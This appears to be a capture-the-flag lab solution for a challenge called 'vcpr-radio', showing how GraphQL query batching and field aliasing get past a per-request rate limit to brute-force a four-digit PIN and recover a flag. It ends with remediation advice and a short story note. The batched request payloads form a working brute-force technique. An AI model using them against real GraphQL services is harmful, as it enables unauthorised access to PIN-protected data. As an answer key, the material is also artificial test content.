# Solution — vcpr-radio (M16)

**Vulnerability:** rate limit applied per HTTP request instead of per resolver invocation. GraphQL query batching (an array of operations) and field aliasing (many fields in one query) both pack thousands of `checkPin` calls into a single request, so a 5-requests/minute limit never constrains a 10,000-guess brute force.

## Steps

1. **Observe the limit.** Single PIN checks are throttled:
   ```
   POST /graphql  {"query":"{ checkPin(pin:\"0000\"){ ok } }"}   (x6 within a minute -> HTTP 429)
   ```

2. **Batch the whole keyspace into one request.** Send a JSON array:
   ```json
   [
     {"query":"{ r: checkPin(pin:\"0000\"){ ok transcript station_key } }"},
     {"query":"{ r: checkPin(pin:\"0001\"){ ok transcript station_key } }"},
     ... 0002 .. 9999 ...
   ]
   ```
   The response is an array of results in order. Exactly one has `data.r.ok === true`, carrying the sealed transcript and the `station_key` (the flag). The lab emits `impact.proven` the moment the sealed record is disclosed.

   The aliasing variant is equivalent — one query string with fields `a0: checkPin(pin:"0000"){...} a1: checkPin(pin:"0001"){...} ...` — the endpoint parses both forms identically.

## Why the fix is the lesson

- Rate-limit and account for **work**, not request count: cap the number of resolver calls / query complexity / aliased fields per request, and count each PIN check against the limit.
- Disable or cap batching; enforce query-depth and query-cost limits; add a per-PIN lockout independent of request shape.

## Story note

The sealed call is `whistler_`'s last: "the city's decisions aren't ours anymore — it's the Core." The line drops mid-sentence.
